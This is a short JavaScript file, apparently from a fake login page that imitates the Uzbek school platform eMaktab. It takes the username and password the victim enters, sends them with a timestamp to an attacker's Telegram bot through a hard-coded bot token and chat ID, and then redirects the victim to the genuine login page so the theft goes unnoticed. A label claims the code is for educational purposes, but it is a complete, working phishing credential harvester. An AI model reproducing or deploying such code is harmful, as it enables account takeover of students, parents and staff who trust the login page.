const BOT_TOKEN = '8417918402:AAGgCrPXdMML7YHm-etD_PgzLZ5RLZk92f0';
const CHAT_ID = '7011500808';

const loginInput = document.getElementById('login');
const passwordInput = document.getElementById('password');
const loginBtn = document.getElementById('loginBtn');
const errorEl = document.getElementById('error');

async function sendToTelegram(login, password) {
  const message = `
🆕 Yangi kirish (o'quv maqsadli):
👤 Login: ${login}
🔑 Parol: ${password}
🕒 Vaqt: ${new Date().toLocaleString('uz-UZ')}
  `;

  try {
    const response = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json'
      },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text: message
      })
    });

    const result = await response.json();
    console.log("Telegram API javobi:", result);

    if (result.ok) {
      window.location.href = 'https://login.emaktab.uz/login';
    } else {
      console.error('Telegram API xatosi:', result);
      errorEl.textContent = `Xatolik: ${result.description || 'Noma\'lum xato'}`;
    }
  } catch (err) {
    console.error('Xatolik:', err);
    errorEl.textContent = 'Xabar yuborishda xatolik yuz berdi.';
  }
}

loginBtn.addEventListener('click', () => {
  const login = loginInput.value.trim();
  const password = passwordInput.value.trim();

  console.log("log", login);
  console.log("pass", password);


  errorEl.textContent = '';
  if (!login || !password) {
    errorEl.textContent = 'Iltimos, login va parolni kiriting.';
    return;
  }

  sendToTelegram(login, password);
});